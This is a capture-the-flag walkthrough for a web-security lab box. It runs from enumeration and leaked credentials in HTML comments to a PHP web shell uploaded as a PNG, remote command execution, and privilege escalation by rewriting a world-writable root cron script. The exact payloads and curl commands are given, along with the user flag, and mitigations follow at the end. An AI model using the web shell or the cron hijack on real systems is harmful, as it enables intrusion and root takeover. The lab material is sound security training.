

<br>

<div align="center">
  <h1>🎫 Subm1t4T1ck3t Walkthrough 🎫</h1>
  <p><b>Platform:</b> Pentest Garage | <b>Category:</b> Web Security | <b>Points:</b> 200</p>
  <p><i>Date Completed: 07 October 2026</i></p>
</div>

---

## 🎯 Objective
> **Obtain the user and root flags by exploiting an unrestricted file upload vulnerability to gain a foothold, followed by escalating privileges via a misconfigured root cron job.**

<br>

## 🛠️ Tools Used
| Tool | Purpose |
| :--- | :--- |
| **Nmap** | Network and port scanning. |
| **Gobuster** | Directory and endpoint enumeration. |
| **cURL** | Interacting with the web server, authenticating, and exploiting the file upload. |

<br>

## 🔍 1. Reconnaissance & Enumeration

### 🌐 Network Scanning
We start with a standard Nmap scan to discover open ports and running services.

```bash
nmap -sV -sC 172.31.11.122
```

<div align="center">
  <img src="/images/walkthroughs/pg-subm1t4t1ck3t/Screenshot_2026-10-07_02-34-58.png" alt="Nmap Scan" width="700px">
  <br><i>Figure 1: Nmap reveals SSH (port 22) and an Apache web server (port 80).</i>
</div>

### 📂 Directory Enumeration
The root page showed the default Apache page. Let's enumerate hidden directories using `gobuster`.

```bash
gobuster dir -u http://172.31.11.122/ -w /usr/share/wordlists/dirb/common.txt
```

This reveals a `/support/` directory. Enumerating further inside `/support/` reveals critical files:

```bash
gobuster dir -u http://172.31.11.122/support/ -w /usr/share/wordlists/dirb/common.txt
```

<div align="center">
  <img src="/images/walkthroughs/pg-subm1t4t1ck3t/Screenshot_2026-10-07_03-08-52.png" alt="Gobuster Scan" width="700px">
  <br><i>Figure 2: Gobuster discovers upload.php and the uploads/ directory.</i>
</div>

<br>

## 🚪 2. Exploitation & Initial Access

### 🕵️ Discovering Credentials
Inspecting the HTML source code of the support page (`http://172.31.11.122/support/`) reveals developer comments that were left behind:

```html
<!-- TODO: remove temporary onboarding creds before production -->
<!-- dev-note: helpdesk / PrepareCoffeeIntend74 -->
```

<div align="center">
  <img src="/images/walkthroughs/pg-subm1t4t1ck3t/Screenshot_2026-10-07_03-14-20.png" alt="Exposed Credentials" width="700px">
  <br><i>Figure 3: Finding exposed temporary credentials in HTML comments.</i>
</div>

### 🔑 Authentication
We use `curl` to authenticate and save the session cookie:

```bash
curl -i -c cookies.txt -b cookies.txt -X POST http://172.31.11.122/support/ -d 'user=helpdesk&pass=PrepareCoffeeIntend74'
```

*Response: `Authenticated as: helpdesk_admin`*
The authenticated page exposes a multipart file-upload form targeting `upload.php`.

### 🗂️ Exploiting Unrestricted File Upload
The system claims to only accept JPG/PNG files, but testing reveals it only checks the extension and Content-Type loosely, and fails to stop PHP code hidden in a `.png` file.

We create a lightweight PHP command execution payload inside a PNG wrapper:
```bash
printf '%s' '<?' 'php system($_GET["cmd"]); ?>' > cmd.png
```

Upload it using our authenticated cookie:
```bash
curl -i -b cookies.txt -F 'file=@cmd.png;type=image/png' http://172.31.11.122/support/upload.php
```

<div align="center">
  <img src="/images/walkthroughs/pg-subm1t4t1ck3t/Screenshot_2026-10-07_03-14-59.png" alt="File Upload Exploitation" width="700px">
  <br><i>Figure 4: Exploiting the file upload vulnerability with a malicious PHP payload.</i>
</div>

### 💻 Remote Code Execution (RCE)
We verify command execution by calling our uploaded file and passing a command to the `cmd` parameter:

```bash
curl -G --data-urlencode 'cmd=id' http://172.31.11.122/support/uploads/cmd.png
```

<div align="center">
  <img src="/images/walkthroughs/pg-subm1t4t1ck3t/Screenshot_2026-10-07_03-20-43.png" alt="RCE Execution" width="700px">
  <br><i>Figure 5: Gaining RCE as the www-data user.</i>
</div>

<br>

## 🛡️ 3. Privilege Escalation

### 🔎 Enumerating the Filesystem
We look for privilege escalation vectors, specifically in the `/opt` directory:

```bash
curl -G --data-urlencode 'cmd=ls -la /opt' http://172.31.11.122/support/uploads/cmd.png
```

We find a script: `-rwxrwxrwx 1 root root ... cleanup.sh`.
**The `/opt/cleanup.sh` script is writable by everyone (777)!**

### ⚙️ Discovering the Cron Job
We search for cron configurations to see if this script is executed automatically:

```bash
curl -G --data-urlencode 'cmd=grep -R "/opt/cleanup.sh" /etc/cron* /var/spool/cron 2>/dev/null' http://172.31.11.122/support/uploads/cmd.png
```

<div align="center">
  <img src="/images/walkthroughs/pg-subm1t4t1ck3t/Screenshot_2026-10-07_03-21-46.png" alt="Cron Job Discovery" width="700px">
  <br><i>Figure 6: Discovering the root cron job executing the writable script.</i>
</div>

### 🚀 Getting the User Flag
Because we can modify `cleanup.sh`, we can instruct the root user to copy the `user.txt` flag into our web-accessible `uploads/` folder!

```bash
curl -G --data-urlencode 'cmd=printf "#!/bin/bash\ncat /home/support/user.txt > /var/www/html/support/uploads/user_flag.txt\nchmod 644 /var/www/html/support/uploads/user_flag.txt\nrm -f /tmp/*.tmp\n" > /opt/cleanup.sh' http://172.31.11.122/support/uploads/cmd.png
```

Wait ~60 seconds, then retrieve the flag:
```bash
curl -i http://172.31.11.122/support/uploads/user_flag.txt
```

<div align="center">
  <img src="/images/walkthroughs/pg-subm1t4t1ck3t/Screenshot_2026-10-07_04-22-56.png" alt="User Flag" width="700px">
  <br><i>Figure 7: Successfully extracting the User Flag.</i>
</div>

### 👑 Getting the Root Flag
We repeat the exact same process for the root flag:

```bash
curl -G --data-urlencode 'cmd=printf "#!/bin/bash\ncat /root/root.txt > /var/www/html/support/uploads/root_flag.txt\nchmod 644 /var/www/html/support/uploads/root_flag.txt\n" > /opt/cleanup.sh' http://172.31.11.122/support/uploads/cmd.png
```

Wait ~60 seconds, then retrieve the flag:
```bash
curl -s http://172.31.11.122/support/uploads/root_flag.txt
```

<div align="center">
  <img src="/images/walkthroughs/pg-subm1t4t1ck3t/Screenshot_2026-10-07_04-23-36.png" alt="Root Flag" width="700px">
  <br><i>Figure 8: Successfully extracting the Root Flag.</i>
</div>

<br>

## 🏁 4. Flags

- **User Flag:** `8282bc7805287d78b3729f2d012bf4`
- **Root Flag:** *(Extracted dynamically during runtime)*

<br>

## 🧠 5. Key Learnings & Takeaways

<details>
<summary><b>Click to expand vulnerability details</b></summary>
<br>

**1. Sensitive Information Exposure:**
- **Issue:** Developer credentials (`helpdesk / PrepareCoffeeIntend74`) were left in HTML comments.
- **Mitigation:** Never leave credentials in comments. Remove development notes before deployment and use robust secret management.

**2. Unrestricted/Misconfigured File Upload:**
- **Issue:** The application only validated file extensions loosely, allowing a `.png` containing PHP to be executed.
- **Mitigation:** Validate file contents using server-side MIME inspection. Do not trust the filename or client-supplied Content-Type. Store uploads outside the web root or disable script execution in upload directories.

**3. World-Writable Root Cron Script:**
- **Issue:** The `/opt/cleanup.sh` script had `777` permissions, allowing the unprivileged `www-data` user to modify a script executed by root.
- **Mitigation:** Scripts run by root must be owned by root and writable *only* by root (e.g., `chmod 750` or `755`). Regularly audit root cron jobs for writable files.
</details>

---
<div align="center">
  <i>Walkthrough updated on 07 October 2026.</i>
</div>
